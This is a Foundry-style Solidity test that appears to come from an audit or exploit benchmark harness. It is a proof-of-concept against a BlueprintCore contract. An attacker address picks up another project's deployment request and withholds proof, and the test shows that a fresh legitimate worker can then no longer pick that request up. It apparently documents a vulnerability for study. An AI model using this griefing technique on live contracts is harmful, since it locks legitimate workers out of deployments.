// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L00_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant WORKER2 = address(0xCAFE);
    address constant WORKER3 = address(0xD00D);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        bytes32 reqA = blueprint.createProjectIDAndDeploymentRequest(projectA, "proposalA", "urlA");
        bytes32 reqB = blueprint.createProjectIDAndDeploymentRequest(projectB, "proposalB", "urlB");

        // Before attack: a legitimate worker can pick up request A.
        vm.prank(WORKER2);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projectA, reqA))
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        // Attack: malicious worker picks up request B and withholds proof.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectB, reqB);

        // After attack: a fresh legitimate worker cannot pick up request B.
        vm.prank(WORKER3);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projectB, reqB))
        );
        assertFalse(okAfter, "fresh pickup after attack should revert");
    }
}
